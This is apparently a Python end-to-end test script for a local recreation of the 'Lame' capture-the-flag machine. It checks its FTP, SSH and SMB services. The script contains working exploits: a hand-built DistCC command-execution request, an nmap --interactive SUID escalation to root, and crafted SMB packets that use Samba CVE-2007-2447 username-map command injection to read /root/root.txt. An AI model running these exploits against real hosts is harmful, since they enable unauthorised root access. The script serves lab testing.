#!/usr/bin/env python3
"""External player-path E2E verification for HTB Lame (real upstream Samba 3.0.20 CVE-2007-2447)."""

import ftplib
import json
import os
import re
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT_DIR = Path(__file__).resolve().parents[3]
MANIFEST_PATH = ROOT_DIR / "labs" / "lame" / "flags" / "manifest.json"
CHALLENGE_PATH = ROOT_DIR / "challenges" / "lame" / "Lame FTP 与 SMB 服务漏洞.md"

TARGET_HOST = os.environ.get("LAME_HOST", "127.0.0.1")
FTP_PORT = int(os.environ.get("LAME_FTP_PORT", "21"))
SSH_PORT = int(os.environ.get("LAME_SSH_PORT", "22"))
SMB139_PORT = int(os.environ.get("LAME_SMB139_PORT", "139"))
SMB_PORT = int(os.environ.get("LAME_SMB_PORT", "445"))

DISTCC_PORT = int(os.environ.get("LAME_DISTCC_PORT", "3632"))


def distcc_exec(command: str) -> str:
    command_arg = f"sh -c '({command})'".encode("ascii")
    request = b"".join([
        b"DIST00000001",
        b"ARGC00000008",
        b"ARGV00000002sh",
        b"ARGV00000002-c",
        f"ARGV{len(command_arg):08x}".encode("ascii"),
        command_arg,
        b"ARGV00000001#",
        b"ARGV00000002-c",
        b"ARGV00000006main.c",
        b"ARGV00000002-o",
        b"ARGV00000006main.o",
        b"DOTI00000001A\n",
    ])
    response = bytearray()
    with socket.create_connection((TARGET_HOST, DISTCC_PORT), timeout=10) as sock:
        sock.settimeout(10)
        sock.sendall(request)
        while b"DOTO00000000" not in response:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response.extend(chunk)
    matches = list(re.finditer(rb"SOUT([0-9a-fA-F]{8})", response))
    assert matches, f"DistCC response missing stdout: {bytes(response)!r}"
    chunks = []
    for match in matches:
        start = match.end()
        length = int(match.group(1), 16)
        chunks.append(bytes(response[start:start + length]))
    return b"".join(chunks).decode("utf-8", errors="replace")


def check_distcc(flags: dict[str, str]) -> None:
    output = distcc_exec("id; cat /home/makis/user.txt; stat -c '%u:%g:%a' /usr/local/nmap/bin/nmap; /usr/local/nmap/bin/nmap --version")
    assert "uid=1(daemon)" in output, f"DistCC did not execute as daemon: {output!r}"
    assert flags["user"] in output, f"DistCC User Flag missing: {output!r}"
    assert "0:0:4755" in output, f"Original Nmap SUID root mode is missing: {output!r}"
    assert "Nmap version 4.53" in output, f"Expected original Nmap 4.53 binary: {output!r}"

    root_output = distcc_exec(
        'printf "\\041id\\n\\041cat /root/root.txt\\nq\\n" | /usr/local/nmap/bin/nmap --interactive'
    )
    assert "uid=0(root)" in root_output, f"Nmap SUID interactive escape did not become root: {root_output!r}"
    assert flags["root"] in root_output, f"Nmap SUID path did not retrieve Root Flag: {root_output!r}"
    print("[PASS] DistCC daemon foothold -> Nmap 4.53 SUID interactive root; User and Root Flags retrieved")


def check_manifest_and_challenge() -> dict[str, str]:
    manifest = json.loads(MANIFEST_PATH.read_text(encoding="utf-8"))
    flags = {item["id"]: item["value"] for item in manifest["flags"]}
    assert "user" in flags and "root" in flags

    md = CHALLENGE_PATH.read_text(encoding="utf-8")
    assert f'answer: "{flags["user"]}"' in md
    assert f'answer: "{flags["root"]}"' in md
    assert "/home/makis/user.txt" not in md
    print("[PASS] Manifest and Challenge quiz answers are synchronized")
    return flags


def check_ftp() -> None:
    ftp = ftplib.FTP()
    ftp.connect(TARGET_HOST, FTP_PORT, timeout=10)
    banner = ftp.getwelcome()
    assert "220" in banner and "vsFTPd 2.3.4" in banner, f"Unexpected FTP banner: {banner}"
    resp = ftp.login("anonymous", "test@example.com")
    assert "230" in resp, f"Expected anonymous FTP allowed (230), got: {resp}"
    entries = ftp.nlst()
    assert entries == [], f"Expected empty FTP directory, got: {entries}"
    ftp.quit()
    print("[PASS] FTP anonymous login allowed (empty dir, vsFTPd 2.3.4 rabbit hole)")


def check_ssh_banner() -> None:
    with socket.create_connection((TARGET_HOST, SSH_PORT), timeout=10) as sock:
        banner = sock.recv(256).decode("utf-8", errors="ignore").strip()
    assert banner.startswith("SSH-2.0-"), f"Unexpected SSH banner: {banner!r}"
    print(f"[PASS] SSH port {SSH_PORT} reachable ({banner})")


def check_smb139() -> None:
    # TCP/139 is the NetBIOS session service used by the original Samba exploit.
    # Share enumeration is performed separately over TCP/445; modern smbclient
    # versions do not reliably negotiate the legacy 139 path with this target.
    with socket.create_connection((TARGET_HOST, SMB139_PORT), timeout=10):
        pass
    print(f"[PASS] SMB/NetBIOS session port {SMB139_PORT} reachable")


def check_smb_shares() -> None:
    out = subprocess.check_output(
        ["smbclient", "-N", "--option=client min protocol=NT1", "-p", str(SMB_PORT), "-L", f"//{TARGET_HOST}"],
        text=True,
        stderr=subprocess.STDOUT,
        timeout=15,
    )
    assert "tmp" in out and "opt" in out and "print$" in out and "3.0.20" in out, (
        f"Unexpected SMB listing: {out}"
    )

    # Verify opt denies anonymous access
    opt_res = subprocess.run(
        ["smbclient", "-N", "--option=client min protocol=NT1", "-p", str(SMB_PORT), f"//{TARGET_HOST}/opt", "-c", "ls"],
        capture_output=True,
        text=True,
        timeout=15,
    )
    assert opt_res.returncode != 0 or "NT_STATUS_ACCESS_DENIED" in (opt_res.stdout + opt_res.stderr), (
        f"opt share should deny anonymous access: {opt_res.stdout} {opt_res.stderr}"
    )

    # Verify tmp allows anonymous write & cleanup
    with tempfile.TemporaryDirectory() as tmpdir:
        test_file = Path(tmpdir) / "lame_e2e_probe.txt"
        test_file.write_text("ok", encoding="utf-8")
        try:
            subprocess.check_call(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", f"put {test_file} lame_e2e_probe.txt",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
            )
        finally:
            subprocess.run(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", "del lame_e2e_probe.txt",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
                check=False,
            )
    print("[PASS] SMB 3.0.20 share listing, opt denied, and tmp anonymous RW verified")


def _nbss(payload: bytes) -> bytes:
    return b"\x00" + struct.pack(">I", len(payload))[1:] + payload


def _smb_negotiate_ntlm() -> bytes:
    header = (
        b"\xffSMB"
        + b"\x72"              # SMB_COM_NEGOTIATE
        + b"\x00\x00\x00\x00"  # NT Status
        + b"\x18"              # Flags
        + b"\x01\x28"          # Flags2
        + b"\x00" * 12         # PID high, signature, reserved
        + b"\x00\x00"          # TID
        + b"\x01\x00"          # PID
        + b"\x00\x00"          # UID
        + b"\x00\x00"          # MID
    )
    dialects = b"\x02NT LM 0.12\x00"
    body = b"\x00" + struct.pack("<H", len(dialects)) + dialects
    return _nbss(header + body)


def _smb_session_setup_usermap(username: str, password: str = "") -> bytes:
    header = (
        b"\xffSMB"
        + b"\x73"              # SMB_COM_SESSION_SETUP_ANDX
        + b"\x00\x00\x00\x00"
        + b"\x18"
        + b"\x01\x20"          # ASCII strings (no Unicode flag needed)
        + b"\x00" * 12
        + b"\x00\x00"
        + b"\x01\x00"
        + b"\x00\x00"
        + b"\x00\x00"
    )
    pass_b = password.encode("ascii")
    user_b = username.encode("ascii") + b"\x00"
    domain_b = b"WORKGROUP\x00"
    os_b = b"Unix\x00"
    lanman_b = b"Samba\x00"
    data = pass_b + user_b + domain_b + os_b + lanman_b
    # WordCount = 13 words (26 bytes):
    # B(1)+B(1)+H(2)+H(2)+H(2)+H(2)+I(4)+H(2)+H(2)+I(4)+I(4) = 26
    params = struct.pack(
        "<BBHHHHIHHII",
        0xFF,          # AndXCommand (none)
        0,             # AndXReserved
        0,             # AndXOffset
        4356,          # MaxBufferSize
        10,            # MaxMpxCount
        1,             # VcNumber
        0,             # SessionKey
        len(pass_b),   # ANSI PasswordLength
        0,             # Unicode PasswordLength
        0,             # Reserved
        0,             # Capabilities
    )
    body = b"\x0d" + params + struct.pack("<H", len(data)) + data
    return _nbss(header + body)


def exploit_samba_cve_2007_2447(flags: dict[str, str]) -> None:
    # Write id, user.txt, and root.txt into /tmp/.lame_e2e_out via real CVE-2007-2447
    # then read and delete it via anonymous SMB /tmp share (no docker exec, no reverse listener needed!)
    marker = "lame_e2e_out.txt"
    cmd = f"id > /tmp/{marker}; cat /home/makis/user.txt >> /tmp/{marker}; cat /root/root.txt >> /tmp/{marker}"
    username = f"/=`nohup sh -c '{cmd}'`"

    with socket.create_connection((TARGET_HOST, SMB139_PORT), timeout=10) as sock:
        sock.sendall(_smb_negotiate_ntlm())
        sock.recv(4096)
        sock.sendall(_smb_session_setup_usermap(username))
        try:
            sock.settimeout(3.0)
            sock.recv(4096)
        except socket.timeout:
            pass

    time.sleep(1.5)

    with tempfile.TemporaryDirectory() as tmpdir:
        local_out = Path(tmpdir) / marker
        try:
            subprocess.check_call(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", f"get {marker} {local_out}",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
            )
            content = local_out.read_text(encoding="utf-8", errors="ignore")
        finally:
            subprocess.run(
                [
                    "smbclient", "-N", "--option=client min protocol=NT1",
                    "-p", str(SMB_PORT), f"//{TARGET_HOST}/tmp",
                    "-c", f"del {marker}",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=15,
                check=False,
            )

    assert "uid=0(root)" in content, f"CVE-2007-2447 did not execute as root: {content!r}"
    assert flags["user"] in content, f"User flag missing from CVE-2007-2447 output: {content!r}"
    assert flags["root"] in content, f"Root flag missing from CVE-2007-2447 output: {content!r}"
    print("[PASS] Real Samba 3.0.20 CVE-2007-2447 executed as root; User & Root Flags retrieved")


def main() -> int:
    flags = check_manifest_and_challenge()
    check_ftp()
    check_ssh_banner()
    check_smb139()
    check_smb_shares()
    check_distcc(flags)
    exploit_samba_cve_2007_2447(flags)
    print("[SUCCESS] All Lame E2E checks passed!")
    return 0


if __name__ == "__main__":
    sys.exit(main())
